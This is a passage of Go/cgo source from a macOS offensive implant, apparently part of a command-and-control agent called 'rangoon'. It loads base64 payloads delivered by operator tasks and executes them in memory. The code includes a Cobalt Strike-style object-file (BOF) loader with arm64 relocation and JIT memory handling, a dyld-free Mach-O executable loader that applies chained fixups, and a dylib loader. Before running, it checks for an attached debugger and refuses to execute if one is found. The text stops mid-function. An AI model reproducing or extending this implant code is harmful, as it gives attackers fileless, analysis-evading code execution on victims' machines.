//go:build darwin
// +build darwin

package implant

/*
#cgo LDFLAGS: -framework Foundation

#include <dlfcn.h>
#include <pthread.h>
#include <stdlib.h>
#include <string.h>
#include <stdio.h>
#include <unistd.h>
#include <fcntl.h>
#include <sys/utsname.h>
#include <dirent.h>
#include <sys/stat.h>

typedef long (*bof_entry_t)(const unsigned char *, unsigned long);
typedef int (*main_entry_t)(int, const char **, const char **, const char **);

static long bof_call_entry(void *fn, const unsigned char *args, unsigned long len) {
	return ((bof_entry_t)fn)(args, len);
}

static void *bof_dlsym(const char *name) {
	return dlsym(RTLD_DEFAULT, name);
}

static void *bof_libc_fallback(const char *name);

// dyld closures only bind referenced symbols; explicit handles over the
// libSystem umbrella expose the full system symbol table for imports
static void *libsys_handles[3] = {NULL, NULL, NULL};
static const char *libsys_paths[3] = {
	"/usr/lib/libSystem.B.dylib",          // umbrella: everything
	"/usr/lib/system/libsystem_c.dylib",   // C runtime
	"/usr/lib/system/libsystem_kernel.dylib" // syscalls (getppid etc.)
};
static void *sys_dlsym(const char *name) {
	for (int i = 0; i < 3; i++) {
		if (libsys_handles[i] == NULL) {
			libsys_handles[i] = dlopen(libsys_paths[i], 1); // RTLD_LAZY
		}
		if (libsys_handles[i] != NULL) {
			void *p = dlsym(libsys_handles[i], name);
			if (p != NULL) return p;
		}
	}
	return NULL;
}
// dlsym wants names WITHOUT the C leading underscore; the static
// fallback table is keyed WITH it. Accept either, try both.
static void *resolve_symbol(const char *name) {
	void *p = dlsym(RTLD_DEFAULT, name);
	if (p == NULL && name[0] == '_') p = sys_dlsym(name + 1);
	if (p == NULL) p = sys_dlsym(name);
	if (p == NULL) p = bof_libc_fallback(name);
	return p;
}

// ---- BOF output API ------------------------------------------------------
// buffers are registered from Go (package-level arrays do not move), so
// no C globals are referenced across the boundary
static unsigned char *bof_out_dst = NULL;
static unsigned long  bof_out_len = 0, bof_out_cap = 0;
static void bof_set_out(unsigned char *dst, unsigned long cap) {
	bof_out_dst = dst; bof_out_cap = cap; bof_out_len = 0;
}
static unsigned long bof_get_len(void) { return bof_out_len; }
static void bof_output_impl(const char *s) {
	while (*s && bof_out_len + 2 < bof_out_cap) {
		bof_out_dst[bof_out_len++] = *s++;
	}
	bof_out_dst[bof_out_len++] = '\n';
}
static void *bof_output_ptr(void) { return (void *)&bof_output_impl; }

// dyld closures only bind referenced symbols; this force-binds common
// libc functions for object-file externs.
#pragma clang diagnostic ignored "-Wdeprecated-declarations"
static unsigned long bof_stack_guard_value = 0x52616e676f6f6e21;
static void bof_stack_fail(void) { abort(); }
static void *bof_libc_fallback(const char *name) {
	struct { const char *n; void *p; } tab[] = {
		{"_memcpy", (void *)&memcpy},      {"___memcpy_chk", (void *)&memcpy},
		{"_memset", (void *)&memset},      {"___memset_chk", (void *)&memset},
		{"_memmove", (void *)&memmove},    {"___memmove_chk", (void *)&memmove},
		{"_strlen", (void *)&strlen},      {"_strcmp", (void *)&strcmp},
		{"_strcpy", (void *)&strcpy},      {"_strncmp", (void *)&strncmp},
		{"_strncpy", (void *)&strncpy},    {"_strcat", (void *)&strcat},
		{"_malloc", (void *)&malloc},      {"_calloc", (void *)&calloc},
		{"_free", (void *)&free},          {"_realloc", (void *)&realloc},
		{"_printf", (void *)&printf},      {"_sprintf", (void *)&sprintf},
		{"_snprintf", (void *)&snprintf},  {"_puts", (void *)&puts},
		{"_exit", (void *)&exit},
		{"_getcwd", (void *)&getcwd},   {"_getenv", (void *)&getenv},
		{"_setenv", (void *)&setenv},   {"_getuid", (void *)&getuid},
		{"_geteuid", (void *)&geteuid}, {"_getpid", (void *)&getpid},
		{"_uname", (void *)&uname},     {"_access", (void *)&access},
		{"_open", (void *)&open},       {"_close", (void *)&close},
		{"_read", (void *)&read},       {"_write", (void *)&write},
		{"_fopen", (void *)&fopen},     {"_fclose", (void *)&fclose},
		{"_fread", (void *)&fread},     {"_fwrite", (void *)&fwrite},
		{"_opendir", (void *)&opendir}, {"_readdir", (void *)&readdir},
		{"_closedir", (void *)&closedir}, {"_stat", (void *)&stat},
		{"_fstat", (void *)&fstat},     {"_sleep", (void *)&sleep},
		{"_usleep", (void *)&usleep},   {"_time", (void *)&time},
		{"_srand", (void *)&srand},     {"_rand", (void *)&rand},
		{"_fprintf", (void *)&fprintf}, {"_fflush", (void *)&fflush},
		{"___stack_chk_guard", (void *)&bof_stack_guard_value},
		{"___stack_chk_fail",  (void *)&bof_stack_fail},
	};
	for (size_t i = 0; i < sizeof(tab) / sizeof(tab[0]); i++) {
		if (strcmp(name, tab[i].n) == 0) return tab[i].p;
	}
	return NULL;
}

// ---- Apple Silicon W^X -----------------------------------------------------
static void bof_jit_writable(void)   { pthread_jit_write_protect_np(0); }
static void bof_jit_executable(void) { pthread_jit_write_protect_np(1); }

// ---- MH_EXECUTE stdout capture ---------------------------------------------
static unsigned char *exec_out_dst = NULL;
static unsigned long  exec_out_cap = 0, exec_out_len = 0;
static void exec_set_out(unsigned char *dst, unsigned long cap) {
	exec_out_dst = dst; exec_out_cap = cap; exec_out_len = 0;
}
static unsigned long exec_get_len(void) { return exec_out_len; }

static int capture_pipe[2] = {-1, -1};
static int saved_stdout = -1, saved_stderr = -1;

static int exec_capture_start(void) {
	if (pipe(capture_pipe) != 0) return -1;
	fflush(stdout);
	saved_stdout = dup(STDOUT_FILENO);
	saved_stderr = dup(STDERR_FILENO);
	if (dup2(capture_pipe[1], STDOUT_FILENO) < 0) return -1;
	if (dup2(capture_pipe[1], STDERR_FILENO) < 0) return -1;
	setvbuf(stdout, NULL, _IONBF, 0);
	return 0;
}

static void exec_capture_stop(void) {
	fflush(stdout);
	// restore the real fds FIRST: the dup'd descriptors hold the pipe
	// write end open, and read() below would block forever on EOF
	if (saved_stdout >= 0) {
		dup2(saved_stdout, STDOUT_FILENO);
		close(saved_stdout);
		saved_stdout = -1;
	}
	if (saved_stderr >= 0) {
		dup2(saved_stderr, STDERR_FILENO);
		close(saved_stderr);
		saved_stderr = -1;
	}
	if (capture_pipe[1] >= 0) close(capture_pipe[1]);
	if (capture_pipe[0] >= 0) {
		ssize_t n = read(capture_pipe[0], exec_out_dst, exec_out_cap - 1);
		exec_out_len = n > 0 ? (unsigned long)n : 0;
		close(capture_pipe[0]);
	}
	capture_pipe[0] = capture_pipe[1] = -1;
}

static int call_main(void *fn) {
	return ((main_entry_t)fn)(0, NULL, NULL, NULL);
}

static void *dlopen_path(const char *path) {
	return dlopen(path, 0x102); // RTLD_NOW | RTLD_GLOBAL
}
static char *dl_err(void) { return dlerror(); }

// ---- debugger check ----------------------------------------------------------
#include <sys/sysctl.h>
static int check_debugger(void) {
	int mib[4] = {CTL_KERN, KERN_PROC, KERN_PROC_PID, getpid()};
	struct kinfo_proc info;
	size_t size = sizeof(info);
	if (sysctl(mib, 4, &info, &size, NULL, 0) == 0) {
		return (info.kp_proc.p_flag & P_TRACED) != 0;
	}
	return 0;
}
*/
import "C"

import (
	"bytes"
	"debug/macho"
	"encoding/base64"
	"encoding/binary"
	"fmt"
	"os"
	"path/filepath"
	"runtime"
	"sync"
	"time"
	"unsafe"

	"golang.org/x/sys/unix"
)

// ------------------------------------------------------------------ */
/* public API (dispatched from tasks.go)                              */
/* ------------------------------------------------------------------ */

var machoRunMu sync.Mutex // serialize native execution + output buffers

// package-level arrays: stable addresses, registered into C per run
var bofOutBuf [131072]byte
var execOutBuf [131072]byte

// segmentsOf returns LC_SEGMENT_64 entries in load-command order.
func segmentsOf(f *macho.File) []*macho.Segment {
	var out []*macho.Segment
	for _, l := range f.Loads {
		if s, ok := l.(*macho.Segment); ok {
			out = append(out, s)
		}
	}
	return out
}

// runMachOModule loads and executes a Mach-O image from base64.
func runMachOModule(binaryB64 string, _ []string) (string, error) {
	if C.check_debugger() == 1 {
		return "", fmt.Errorf("macho: debugger detected")
	}
	data, err := base64.StdEncoding.DecodeString(binaryB64)
	if err != nil {
		return "", fmt.Errorf("macho: decode: %w", err)
	}
	f, err := macho.NewFile(bytes.NewReader(data))
	if err != nil {
		return "", fmt.Errorf("macho: parse: %w", err)
	}
	switch f.Type {
	case macho.TypeExec:
		return executeMachOExecutableInMemory(data)
	case macho.TypeObj:
		return executeMachOObject(data, nil)
	default:
		return "", fmt.Errorf("macho: unsupported filetype (use 'dylib' for dylibs)")
	}
}

// loadAndRunBOF is the CS-style object entry: go(args, argsLen).
func loadAndRunBOF(objB64, argsB64 string) (string, error) {
	obj, err := base64.StdEncoding.DecodeString(objB64)
	if err != nil {
		return "", fmt.Errorf("bof: bad object base64: %w", err)
	}
	var args []byte
	if argsB64 != "" {
		if args, err = base64.StdEncoding.DecodeString(argsB64); err != nil {
			return "", fmt.Errorf("bof: bad args base64: %w", err)
		}
	}
	return executeMachOObject(obj, args)
}

// runDylibModule loads a dylib via dlopen from a temp file (constructors
// run). v1: disk-backed; in-memory dylib loading is future work.
func runDylibModule(dylibB64 string) (string, error) {
	data, err := base64.StdEncoding.DecodeString(dylibB64)
	if err != nil {
		return "", fmt.Errorf("dylib: decode: %w", err)
	}
	tmp := filepath.Join(os.TempDir(), fmt.Sprintf("rangoon_%d.dylib", time.Now().UnixNano()))
	if err := os.WriteFile(tmp, data, 0o755); err != nil {
		return "", fmt.Errorf("dylib: write: %w", err)
	}
	defer os.Remove(tmp)

	cn := C.CString(tmp)
	defer C.free(unsafe.Pointer(cn))
	var h unsafe.Pointer
	// capture constructor stdout/stderr around dlopen
	machoRunMu.Lock()
	runtime.LockOSThread()
	C.exec_set_out((*C.uchar)(unsafe.Pointer(&execOutBuf[0])), C.ulong(len(execOutBuf)))
	if cr := C.exec_capture_start(); cr == 0 {
		h = C.dlopen_path(cn)
		C.exec_capture_stop()
	} else {
		h = C.dlopen_path(cn)
	}
	runtime.UnlockOSThread()
	machoRunMu.Unlock()
	if h == nil {
		return "", fmt.Errorf("dylib: dlopen: %s", C.GoString(C.dl_err()))
	}
	out := string(execOutBuf[:C.exec_get_len()])
	if out == "" {
		out = "(no constructor output)"
	}
	return "dylib loaded:\n" + out, nil
}

// runPayload auto-detects and runs any payload type.
func runPayload(payloadB64 string, payloadType string) (string, error) {
	data, err := base64.StdEncoding.DecodeString(payloadB64)
	if err != nil {
		return "", fmt.Errorf("payload: decode: %w", err)
	}
	if payloadType == "" {
		if f, perr := macho.NewFile(bytes.NewReader(data)); perr == nil {
			switch f.Type {
			case macho.TypeExec:
				payloadType = "macho"
			case macho.TypeDylib:
				payloadType = "dylib"
			case macho.TypeObj:
				payloadType = "object"
			}
			f.Close()
		} else if bytes.HasPrefix(data, []byte("\x00asm")) {
			payloadType = "wasm"
		}
	}
	switch payloadType {
	case "macho":
		return runMachOModule(payloadB64, nil)
	case "dylib":
		return runDylibModule(payloadB64)
	case "object", "bof":
		return loadAndRunBOF(payloadB64, "")
	case "wasm":
		return runWASMModule(payloadB64, nil)
	default:
		return "", fmt.Errorf("payload: unknown type %q", payloadType)
	}
}

// ------------------------------------------------------------------ */
/* MH_OBJECT loader (BOF: relocations + injected API + output)         */
/* ------------------------------------------------------------------ */

func executeMachOObject(obj []byte, args []byte) (string, error) {
	if len(args) > 0 && args[len(args)-1] != 0 {
		args = append(args, 0) // NUL-terminate for C string consumers
	}
	f, err := macho.NewFile(bytes.NewReader(obj))
	if err != nil {
		return "", fmt.Errorf("bof: parse: %w", err)
	}
	if f.Magic != macho.Magic64 || f.Type != macho.TypeObj {
		return "", fmt.Errorf("bof: want a 64-bit MH_OBJECT (clang -c -fno-pic)")
	}
	if f.Cpu != macho.CpuArm64 {
		return "", fmt.Errorf("bof: arm64 objects only in v1")
	}

	machoRunMu.Lock()
	defer machoRunMu.Unlock()
	runtime.LockOSThread()
	defer runtime.UnlockOSThread()

	// section layout mirrors the object's own packed image: each section
	// sits at its file-offset delta from the first section. Symbol
	// n_values are offsets in this same image, so they resolve verbatim.
	type placed struct{ base uint64 }
	sects := make([]placed, len(f.Sections))
	firstOff := f.Sections[0].Offset
	total := uint64(0)
	for i, s := range f.Sections {
		sects[i] = placed{base: uint64(s.Offset) - uint64(firstOff)}
		if end := sects[i].base + uint64(s.Size); end > total {
			total = end
		}
	}
	if total == 0 {
		return "", fmt.Errorf("bof: no sections")
	}
	pageSize := uint64(unix.Getpagesize())
	trampPool := 4 * pageSize
	mapLen := (total + trampPool + pageSize - 1) &^ (pageSize - 1)

	usingJIT := true
	codeAddr := uintptr(C.bof_output_ptr())
	hint := (codeAddr - 32<<20) &^ 0x3FFF
	mem, err := unix.Mmap(-1, int64(hint), int(mapLen),
		unix.PROT_READ|unix.PROT_WRITE|unix.PROT_EXEC,
		unix.MAP_PRIVATE|unix.MAP_ANON|unix.MAP_JIT)
	if err != nil {
		usingJIT = false
		if mem, err = unix.Mmap(-1, 0, int(mapLen),
			unix.PROT_READ|unix.PROT_WRITE|unix.PROT_EXEC,
			unix.MAP_PRIVATE|unix.MAP_ANON); err != nil {
			return "", fmt.Errorf("bof: mmap exec: %w", err)
		}
	}
	defer unix.Munmap(mem)
	base := uint64(uintptr(unsafe.Pointer(&mem[0])))
	if usingJIT {
		C.bof_jit_writable()
	}

	for i, s := range f.Sections {
		sdata, derr := s.Data()
		if derr != nil {
			return "", fmt.Errorf("bof: section %s: %w", s.Name, derr)
		}
		copy(mem[sects[i].base:], sdata)
	}

	if os.Getenv("RG_DBG") != "" {
		fmt.Fprintf(os.Stderr, "DBG base=0x%x jit=%v total=0x%x mapLen=0x%x\n", base, usingJIT, total, mapLen)
		for i, s := range f.Sections {
			fmt.Fprintf(os.Stderr, "DBG sect[%d] %s/%s base=0x%x size=0x%x\n", i, s.Seg, s.Name, sects[i].base, s.Size)
		}
	}

	// symbols: defined (external AND local) + resolved externs;
	// sym.Value is an offset within its section
	const nExt = 0x01
	symAddr := make(map[uint32]uint64)
	for i, sym := range f.Symtab.Syms {
		if sym.Sect != 0 {
			if int(sym.Sect) >= 1 && int(sym.Sect) <= len(sects) {
				symAddr[uint32(i)] = base + sym.Value // RUNTIME address
			}
			continue
		}
		if sym.Type&nExt == 0 {
			continue // debug/stab entries
		}
		if sym.Name == "bof_output" || sym.Name == "_bof_output" {
			symAddr[uint32(i)] = uint64(uintptr(C.bof_output_ptr()))
			continue
		}
		cn := C.CString(sym.Name)
		p := C.resolve_symbol(cn)
		C.free(unsafe.Pointer(cn))
		if p == nil {
			return "", fmt.Errorf("bof: unresolved extern %q", sym.Name)
		}
		symAddr[uint32(i)] = uint64(uintptr(p))
	}

	// trampolines: 16-byte absolute-jump stubs for out-of-range BRANCH26
	trampNext := (total + 15) &^ 15
	trampFor := make(map[uint64]uint64)
	makeTramp := func(target uint64) uint64 {
		if t, ok := trampFor[target]; ok {
			return t
		}
		t := trampNext
		if t+16 > uint64(len(mem)) {
			return 0
		}
		binary.LittleEndian.PutUint32(mem[t:], 0x58000050)   // ldr x16, #8
		binary.LittleEndian.PutUint32(mem[t+4:], 0xD61F0200) // br x16
		binary.LittleEndian.PutUint64(mem[t+8:], target)
		trampNext += 16
		trampFor[target] = t
		return t
	}

	// arm64 relocations
	for si, s := range f.Sections {
		sbase := sects[si].base
		for _, r := range s.Relocs {
			target := func() (uint64, error) {
				if r.Extern {
					if a, ok := symAddr[uint32(r.Value)]; ok {
						return a, nil
					}
					return 0, fmt.Errorf("reloc: unknown symbol %d", r.Value)
				}
				idx := int(r.Value) - 1
				if idx < 0 || idx >= len(sects) {
					return 0, fmt.Errorf("reloc: bad section %d", r.Value)
				}
				return base + sects[idx].base, nil // RUNTIME address
			}
			off := sbase + uint64(r.Addr)
			if off+8 > uint64(len(mem)) {
				return "", fmt.Errorf("reloc oob at +%d", off)
			}
			if os.Getenv("RG_DBG") != "" {
				tv, _ := target()
				fmt.Fprintf(os.Stderr, "DBG reloc sect=%d type=%d extern=%v sym=%d off=+0x%x target=0x%x instr=0x%08x\n",
					si, r.Type, r.Extern, r.Value, off, tv, binary.LittleEndian.Uint32(mem[off:]))
			}
			switch r.Type {
			case 0: // UNSIGNED
				t, terr := target()
				if terr != nil {
					return "", terr
				}
				if r.Len == 3 {
					binary.LittleEndian.PutUint64(mem[off:], t)
				} else if r.Len == 2 {
					binary.LittleEndian.PutUint32(mem[off:], uint32(t))
				} else {
					return "", fmt.Errorf("UNSIGNED len %d", r.Len)
				}
			case 2: // BRANCH26
				t, terr := target()
				if terr != nil {
					return "", terr
				}
				instr := binary.LittleEndian.Uint32(mem[off:])
				delta := int64(t-(base+off)) >> 2
				if delta < -(1<<25) || delta >= (1<<25) {
					tramp := makeTramp(t)
					if tramp == 0 {
						return "", fmt.Errorf("BRANCH26 range + pool full at +%d", off)
					}
					t = base + tramp
					delta = int64(t-(base+off)) >> 2
				}
				binary.LittleEndian.PutUint32(mem[off:], (instr&^0x03FF_FFFF)|uint32(delta)&0x03FF_FFFF)
			case 3, 5: // PAGE21 / GOT_LOAD_PAGE21 (both patch adrp to the symbol page)
				t, terr := target()
				if terr != nil {
					return "", terr
				}
				instr := binary.LittleEndian.Uint32(mem[off:])
				imm := int64((t&^0xFFF)-((base+off)&^0xFFF)) >> 12
				binary.LittleEndian.PutUint32(mem[off:],
					(instr&^(0x3<<29|0x7FFFF<<5))|(uint32(imm&3)<<29)|(uint32((imm>>2)&0x7FFFF)<<5))
			case 4: // PAGEOFF12: add/ldr forming the address directly
				t, terr := target()
				if terr != nil {
					return "", terr
				}
				instr := binary.LittleEndian.Uint32(mem[off:])
				shift := uint32(0)
				if (instr>>24)&0x3B == 0x39 || (instr>>24)&0x3B == 0x3D { // LDR/STR unsigned imm: scale by access size
					shift = (instr >> 30) & 3
				}
				// ADD-immediate imm12 is unshifted
				binary.LittleEndian.PutUint32(mem[off:], (instr&^0xFFF000)|((uint32(t&0xFFF)>>shift)<<10))
			case 6: // GOT_LOAD_PAGEOFF12: pair is `ldr xN,[xN,#imm]` loading
				// through a GOT slot; rewrite the LDR into an ADD that
				// forms the symbol address directly (Rn/Rt/imm12 field
				// positions are identical between the two encodings)
				t, terr := target()
				if terr != nil {
					return "", terr
				}
				instr := binary.LittleEndian.Uint32(mem[off:])
				instr = (instr & 0x3FFFFF) | 0x91000000 // LDR -> ADD
				instr = (instr &^ 0xFFF000) | ((uint32(t & 0xFFF)) << 10)
				binary.LittleEndian.PutUint32(mem[off:], instr)
			default:
				return "", fmt.Errorf("bof: reloc type %d at +%d unsupported (compile -fno-pic)", r.Type, off)
			}
		}
	}

	// entry `_go` - its address may legitimately be 0, so use map presence
	var entryOff uint64
	hasEntry := false
	for i, sym := range f.Symtab.Syms {
		if sym.Name == "go" || sym.Name == "_go" {
			if _, ok := symAddr[uint32(i)]; ok {
				entryOff = symAddr[uint32(i)] - base
				hasEntry = true
				break
			}
		}
	}
	if !hasEntry {
		return "", fmt.Errorf("bof: no 'go' entry point")
	}

	if os.Getenv("RG_DBG") != "" {
		fmt.Fprintf(os.Stderr, "DBG patched 0x14=%08x 0x18=%08x 0x1c=%08x (adrp/add/bl)\n",
			le32(mem[0x14:]), le32(mem[0x18:]), le32(mem[0x1c:]))
		fmt.Fprintf(os.Stderr, "DBG entry: hasEntry=%v entryOff=0x%x first16=% x\n",
			hasEntry, entryOff, mem[entryOff:entryOff+16])
		for i, s := range f.Sections {
			end := sects[i].base + s.Size
			if end > uint64(len(mem)) {
				end = uint64(len(mem))
			}
			fmt.Fprintf(os.Stderr, "DBG sect[%d] %s base=0x%x content=% x\n",
				i, s.Name, sects[i].base, mem[sects[i].base:end])
		}
	}
	if usingJIT {
		C.bof_jit_executable()
	}
	C.bof_set_out((*C.uchar)(unsafe.Pointer(&bofOutBuf[0])), C.ulong(len(bofOutBuf)))
	var argPtr *byte
	var argLen uint64
	if len(args) > 0 {
		argPtr = &args[0]
		argLen = uint64(len(args))
	}
	// also capture printf-style output (fd 1/2) around the call
	C.exec_set_out((*C.uchar)(unsafe.Pointer(&execOutBuf[0])), C.ulong(len(execOutBuf)))
	if cr := C.exec_capture_start(); cr == 0 {
		rc := C.bof_call_entry(unsafe.Pointer(&mem[entryOff]),
			(*C.uchar)(unsafe.Pointer(argPtr)), C.ulong(argLen))
		C.exec_capture_stop()
		_ = rc // void entries leave garbage in x0
	} else {
		C.bof_call_entry(unsafe.Pointer(&mem[entryOff]),
			(*C.uchar)(unsafe.Pointer(argPtr)), C.ulong(argLen))
	}
	out := string(bofOutBuf[:C.bof_get_len()]) // bof_output() API
	if printfOut := string(execOutBuf[:C.exec_get_len()]); printfOut != "" {
		out += printfOut // printf/fd output
	}
	if out == "" {
		out = "(no output)"
	}
	return out, nil
}

// ------------------------------------------------------------------ */
/* MH_EXECUTE in-memory loader (chained fixups + LC_MAIN)             */
/* ------------------------------------------------------------------ */

// raw load command IDs
const (
	lcMain              = 0x80000028
	lcDyldChainedFixups = 0x80000034
)

// executeMachOExecutableInMemory maps a MH_EXECUTE image without dyld,
// applies chained fixups, and calls LC_MAIN with stdout captured.
func executeMachOExecutableInMemory(data []byte) (string, error) {
	f, err := macho.NewFile(bytes.NewReader(data))
	if err != nil {
		return "", fmt.Errorf("macho exec: parse: %w", err)
	}
	if f.Cpu != macho.CpuArm64 {
		return "", fmt.Errorf("macho exec: arm64 only in v1")
	}

	machoRunMu.Lock()
	defer machoRunMu.Unlock()
	runtime.LockOSThread()
	defer runtime.UnlockOSThread()

	// image extent over non-PAGEZERO segments; image is laid out from 0
	segs := segmentsOf(f)
	minVM := uint64(1) << 62
	maxVM := uint64(0)
	for _, s := range segs {
		if s.Name == "__PAGEZERO" || s.Memsz == 0 {
			continue
		}
		if s.Addr < minVM {
			minVM = s.Addr
		}
		if end := s.Addr + s.Memsz; end > maxVM {
			maxVM = end
		}
	}
	if maxVM <= minVM {
		return "", fmt.Errorf("macho exec: no loadable segments")
	}
	slide := minVM
	imageSize := (maxVM - minVM + 0x3FFF) &^ 0x3FFF

	mem, err := unix.Mmap(-1, 0, int(imageSize),
		unix.PROT_READ|unix.PROT_WRITE,
		unix.MAP_PRIVATE|unix.MAP_ANON)
	if err != nil {
		return "", fmt.Errorf("macho exec: mmap: %w", err)
	}
	defer unix.Munmap(mem)
	base := uint64(uintptr(unsafe.Pointer(&mem[0])))
	moff := func(vmaddr uint64) uint64 { return vmaddr - slide }

	// copy segment file data
	for _, s := range segs {
		if s.Filesz == 0 {
			continue
		}
		if int(s.Offset+s.Filesz) > len(data) {
			return "", fmt.Errorf("macho exec: segment %s exceeds file", s.Name)
		}
		copy(mem[moff(s.Addr):], data[s.Offset:s.Offset+s.Filesz])
	}

	// chained fixups (rebase + bind)
	if err := applyChainedFixups(f, data, mem, slide, base); err != nil {
		return "", err
	}

	// entry from LC_MAIN (entryoff is __TEXT-relative file offset)
	entryOff, err := findMainEntryOffset(data)
	if err != nil {
		return "", err
	}

	// flip executable segments to RX now that fixups are applied
	for _, s := range segs {
		if s.Prot&0x4 == 0 { // VM_PROT_EXECUTE
			continue
		}
		off := moff(s.Addr)
		sz := (s.Memsz + 0x3FFF) &^ 0x3FFF
		if err := unix.Mprotect(mem[off:off+sz], unix.PROT_READ|unix.PROT_EXEC); err != nil {
			return "", fmt.Errorf("macho exec: mprotect %s: %w", s.Name, err)
		}
	}

	// run with stdout/stderr captured (RG_DBG=1 leaves fds untouched
	// so a crash trace is visible while debugging)
	if os.Getenv("RG_DBG") == "" {
		C.exec_set_out((*C.uchar)(unsafe.Pointer(&execOutBuf[0])), C.ulong(len(execOutBuf)))
		if rc := C.exec_capture_start(); rc != 0 {
			return "", fmt.Errorf("macho exec: capture pipe failed")
		}
	}
	rc := C.call_main(unsafe.Pointer(&mem[entryOff]))
	if os.Getenv("RG_DBG") == "" {
		C.exec_capture_stop()
	}

	out := string(execOutBuf[:C.exec_get_len()])
	if out == "" {
		out = "(no output)"
	}
	return fmt.Sprintf("main returned %d\n%s", int32(rc), out), nil
}

// findMainEntryOffset scans raw load commands for LC_MAIN.
func findMainEntryOffset(data []byte) (uint64, error) {
	if len(data) < 32 {
		return 0, fmt.Errorf("macho exec: short file")
	}
	le := binary.LittleEndian
	ncmds := le.Uint32(data[16:20])
	off := uint32(32)
	for i := uint32(0); i < ncmds; i++ {
		if int(off)+8 > len(data) {
			return 0, fmt.Errorf("macho exec: load commands truncated")
		}
		cmd := le.Uint32(data[off : off+4])
		size := le.Uint32(data[off+4 : off+8])
		if cmd == lcMain {
			if int(off)+16 > len(data) {
				return 0, fmt.Errorf("macho exec: LC_MAIN truncated")
			}
			return le.Uint64(data[off+8 : off+16]), nil // entryoff
		}
		off += size
	}
	return 0, fmt.Errorf("macho exec: no LC_MAIN")
}

// chained-fixups import formats (mach-o/fixup-chains.h)
const (
	dyldChainImport       = 1 // dyld_chained_import, 4 bytes
	dyldChainImportAddend = 2 // dyld_chained_import_addend, 8 bytes
)

// applyChainedFixups parses LC_DYLD_CHAINED_FIXUPS v0 and applies
// DYLD_CHAINED_PTR_64 rebases and binds across the image.
func applyChainedFixups(f *macho.File, data, mem []byte, slide, base uint64) error {
	blob, err := findChainedFixupsBlob(data)
	if err != nil {
		return err
	}
	le := binary.LittleEndian

	if le.Uint16(blob[0:2]) != 0 {
		return fmt.Errorf("chained fixups: unsupported version %d", le.Uint16(blob[0:2]))
	}
	startsOffset := le.Uint32(blob[4:8])
	importsOffset := le.Uint32(blob[8:12])
	symbolsOffset := le.Uint32(blob[12:16])
	importsCount := le.Uint32(blob[16:20])
	importsFormat := le.Uint32(blob[20:24])

	// imports: lib_ordinal:8 | weak_import:1 | name_offset:23
	type imp struct {
		name   string
		addend int64
	}
	imports := make([]imp, importsCount)
	symPool := blob[symbolsOffset:]
	for i := uint32(0); i < importsCount; i++ {
		var v uint32
		var addend int64
		switch importsFormat {
		case dyldChainImport:
			v = le.Uint32(blob[importsOffset+i*4:])
		case dyldChainImportAddend:
			v = le.Uint32(blob[importsOffset+i*8:])
			addend = int64(int32(le.Uint32(blob[importsOffset+i*8+4:])))
		default:
			return fmt.Errorf("chained fixups: imports format %d unsupported", importsFormat)
		}
		nameOff := v >> 9 // bits 9..31: 23-bit offset into the symbol pool
		if int(nameOff) < len(symPool) {
			if end := bytes.IndexByte(symPool[nameOff:], 0); end > 0 {
				imports[i].name = string(symPool[nameOff : nameOff+uint32(end)])
			}
		}
		imports[i].addend = addend
	}

	// resolve import addresses once
	importAddr := make([]uint64, len(imports))
	for i, im := range imports {
		if im.name == "" {
			return fmt.Errorf("chained fixups: import %d has empty name", i)
		}
		name := im.name
		if name[0] != '_' {
			name = "_" + name
		}
		cn := C.CString(name)
		p := C.resolve_symbol(cn)
		C.free(unsafe.Pointer(cn))
		if p == nil {
			return fmt.Errorf("chained fixups: unresolved import %q", im.name)
		}
		importAddr[i] = uint64(uintptr(p)) + uint64(im.addend)
	}

	// dyld_chained_starts_in_image: seg_count + seg_info_offset[]
	segCount := le.Uint32(blob[startsOffset:])
	segs := segmentsOf(f)
	for segIdx, s := range segs {
		if uint32(segIdx) >= segCount {
			break
		}
		info := le.Uint32(blob[startsOffset+4+uint32(segIdx)*4:])
		if info == 0 {
			continue // no fixups in this segment
		}
		ss := blob[startsOffset+info:]

		// dyld_chained_starts_in_segment (SDK fixup-chains.h):
		//   u32 size | u16 page_size (raw 0x1000/0x4000) | u16 pointer_format
		//   u64 segment_offset | u32 max_valid_pointer | u16 page_count
		//   u16 page_start[]
		pageSize := uint64(le.Uint16(ss[4:6]))
		pointerFormat := le.Uint16(ss[6:8])
		if os.Getenv("RG_DBG") != "" {
			fmt.Fprintf(os.Stderr, "DBG segstarts seg=%s info=0x%x psz=0x%x fmt=%d pc=%d ss[20:24]=% x\n",
				s.Name, info, pageSize, pointerFormat, le.Uint16(ss[20:22]), ss[20:24])
		}
		pageCount := le.Uint16(ss[20:22])
		// format 2 (PTR_64, target=vmaddr) and 6 (PTR_64_OFFSET, target=
		// runtime offset) share the same 64-bit entry layout; our rebase
		// path already treats the target as an offset from image start
		if pointerFormat != 2 && pointerFormat != 6 {
			return fmt.Errorf("chained fixups: pointer format %d unsupported", pointerFormat)
		}

		for p := uint32(0); p < uint32(pageCount); p++ {
			start := le.Uint16(ss[22+p*2:])
			if start == 0xFFFF {
				continue // DYLD_CHAINED_PTR_START_NONE
			}
			// start == 0 is VALID: the chain begins at page offset 0
			pageVM := s.Addr + uint64(p)*pageSize
			off := uint64(start)
			for {
				loc := pageVM - slide + off
				if loc+8 > uint64(len(mem)) {
					break
				}
				entry := le.Uint64(mem[loc:])
				next := (entry >> 51) & 0xFFF
				if os.Getenv("RG_DBG") != "" {
					fmt.Fprintf(os.Stderr, "DBG chain loc=+0x%x entry=0x%016x next=%d seg=%s p=%d off=0x%x\n",
						loc, entry, next, s.Name, p, off)
				}
				if entry&(1<<63) != 0 { // bind
					ord := entry & 0xFFFFFF
					add := int64((entry >> 24) & 0xFF)
					if add >= 128 {
						add -= 256
					}
					if ord < uint64(len(importAddr)) {
						le.PutUint64(mem[loc:], importAddr[ord]+uint64(add))
					}
				} else { // rebase: target is an offset from image start
					target := entry & 0xFFFFFFFFF
					le.PutUint64(mem[loc:], base+target)
				}
				if next == 0 || off+next*4+8 > pageSize {
					break // chains stay within a page
				}
				off += next * 4
			}
		}
	}
	return nil
}

// findChainedFixupsBlob locates the LC_DYLD_CHAINED_FIXUPS payload.
func findChainedFixupsBlob(data []byte) ([]byte, error) {
	if len(data) < 32 {
		return nil, fmt.Errorf("short file")
	}
	le := binary.LittleEndian
	if le.Uint32(data[0:4]) != macho.Magic64 {
		return nil, fmt.Errorf("not macho64")
	}
	ncmds := le.Uint32(data[16:20])
	off := uint32(32)
	for i := uint32(0); i < ncmds; i++ {
		if int(off)+8 > len(data) {
			return nil, fmt.Errorf("load commands truncated")
		}
		cmd := le.Uint32(data[off : off+4])
